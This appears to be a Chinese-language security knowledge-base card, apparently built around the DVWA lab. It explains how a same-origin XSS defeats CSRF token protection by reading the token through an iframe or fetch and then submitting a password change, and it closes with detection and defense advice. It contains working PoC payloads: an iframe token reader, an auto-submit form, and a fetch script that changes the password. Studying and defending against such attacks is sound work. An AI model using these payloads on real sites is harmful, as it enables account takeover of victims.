---
id: web-generic-csrf-xss-same-origin-token-iframe-bypass
title: CSRF Token 被同源 XSS 读取绕过：iframe 取 token 后自动提交改密表单
type: scenario
domain: web
path: web/generic/csrf
technique: csrf-token-bypass-via-same-origin-xss-iframe
tags:
- web
- csrf
- xss
- token
- iframe
- same-origin
- session
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:25:20+08:00'
  notes: 已对照原文与图10-14核对：high 难度 token 防护下，同源 XSS 注入了 iframe ../csrf 并通过 frames[0].document 读取 user_token，随后构造带 token 的自动提交表单改密成功，与卡片原理/PoC 一致；跨域 XHR withCredentials 读取 token 失败、改用同源 iframe 的描述也与原文相符。通用手法未涉及组件版本，未设 affected_versions。未复现 PoC。
url: /docs/web/generic/csrf/web-generic-csrf-xss-same-origin-token-iframe-bypass/
draft: false
kb_aliases:
- 同源 XSS 读取 CSRF Token
- iframe onload 取 token
- CSRF Token 与 XSS 组合
- DVWA high CSRF token 绕过
- frames[0].document 读 token
---

## 一句话结论

当状态变更接口用 CSRF Token 防护、但站点同时存在可在受害者浏览器中执行的同源 XSS 时，XSS 脚本可用同源 iframe 读取表单页里的隐藏 token 字段，再自动提交携带正确 token 的请求，使 Token 防护完全失效，完成改密等操作。

## 原理

- CSRF Token 的防护前提是“攻击者读不到目标站的 token”：跨站攻击页面受同源策略限制，无法读取目标站响应内容；token 又与会话绑定，攻击者拿不到受害会话的 token，因此无法伪造合法请求。
- 同源 XSS 打破了这个前提：脚本在目标源内执行，与目标站同源，可以访问同源 iframe 的 DOM（`frames[0].document`），直接读出改密、转账等页面中 `name="user_token"` 的隐藏字段值。
- 拿到 token 后按正常参数构造请求，服务端校验 token 与会话匹配，误认为是合法页面发起的操作，按受害者身份执行状态变更。
- 为什么不能用跨域 XHR 替代：跨站 `XMLHttpRequest` 即使设置 `withCredentials`，响应仍被同源策略挡住（现代浏览器还要求 CORS 预检），无法读取 token；而 iframe 的 `contentDocument`/`frames[0].document` 访问只在同源时被允许，XSS 恰好提供了这个同源执行环境。因此本链的关键不是绕过同源策略，而是先取得同源执行点。
- XSS 注入点可以是存储型的（留言、昵称、备注等），也可以是反射型；只要受害者打开页面时脚本在目标源内执行即可。

## 触发条件

- 状态变更接口（改密、转账、绑定邮箱、添加管理员等）使用 CSRF Token 防护；
- 目标站存在同源 XSS（存储型或反射型），能在受害者会话中执行，且 XSS 所在页面与 token 页面同源；
- token 出现在受害者可加载的同源页面 DOM 中（如改密表单的隐藏 input）；
- 受害者已登录且会话 Cookie 有效。请求由 XSS 在目标源内发起，天然同源，SameSite 不构成阻碍；
- 若 token 一次性且与具体表单强绑定，或 CSP 禁止 iframe/内联脚本，则链条受阻或需要换用其他注入方式。

## 利用步骤

1. 确认目标状态变更接口有 token 防护：删除或篡改 token 时请求被拒绝。
2. 找同源 XSS 注入点，注入读取 token 的 iframe payload（见 PoC），先弹框确认能取到值。
3. 受害者访问被注入页面时，同源 iframe 加载带 token 的表单页，`onload` 中通过 `frames[0].document.getElementsByName('user_token')[0].value` 读取 token。
4. 用该 token 构造自动提交表单（或直接在 XSS 脚本内用同源 fetch 完成读取加提交），以受害者身份提交状态变更。
5. 验证：用新设置的密码登录成功，或目标数据被修改。

## PoC

读取 token 的 iframe（注入到同源 XSS 点）：

```html
<iframe src="/vulnerabilities/csrf/" onload="alert(frames[0].document.getElementsByName('user_token')[0].value)"></iframe>
```

自动提交表单（`user_token` 为上面读到的受害会话 token）：

```html
<form method="GET" action="http://target/vulnerabilities/csrf/">
  <input type="hidden" name="password_new" value="password">
  <input type="hidden" name="password_conf" value="password">
  <input type="hidden" name="user_token" value="受害会话读到的token">
  <input type="hidden" name="Change" value="Change">
</form>
<script>document.forms[0].submit();</script>
```

同源 fetch 自包含版本（无需手工拷贝 token）：

```javascript
fetch('/vulnerabilities/csrf/').then(r => r.text()).then(t => {
  var token = t.match(/name=['"]user_token['"] value=['"]([^'"]+)/)[1];
  var url = '/vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change&user_token=' + token;
  return fetch(url);
});
```

## 变体与关联

- [[web-generic-csrf-missing-token-state-changing-endpoint]]：目标完全无 Token 时的基础场景；
- [[web-generic-csrf-token-validation-presence-remove-parameter]]、[[web-generic-csrf-token-not-bound-to-session-cross-account-reuse]]：token 实现层面的其它缺陷，与本卡的“同源可读”机制不同；
- [[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]：同一原理（同源 XSS 读 token 后调后台功能）但 sink 是文件上传/编辑的 RCE 链；
- [[web-generic-xss-csp-dangling-markup-base-target-window-name-csrf]]：无脚本执行时用悬挂标记窃取 token 的对照手法；
- 变体：token 在 meta 标签或 JS 变量中时，改用同源 fetch 解析；token 绑定在只读接口 cookie 中时可尝试 Set-Cookie 注入；
- 边界：纯跨站且无 XSS 时本链不成立，需转向 SameSite/Referer/token 校验逻辑缺陷；XSS 页面与 token 页面不同源（如不同子域）时 iframe DOM 不可读。

## 检测与防御

- 检测：同一会话先 GET 表单页、随即在极短时间内提交写操作；Referer/Origin 为站内 XSS 页面；对输入点做 XSS 扫描并关联 token 端点。
- 防御：根治 XSS（输出编码、CSP）是前提，CSRF Token 不能防御同源 XSS；敏感操作要求旧密码或二次认证；token 与会话绑定、按表单一次性使用只能提高难度，不能阻止同源脚本读取。
- 响应：发现同类事件时同时排查 XSS 注入源与状态变更接口，重置受影响账户凭据。
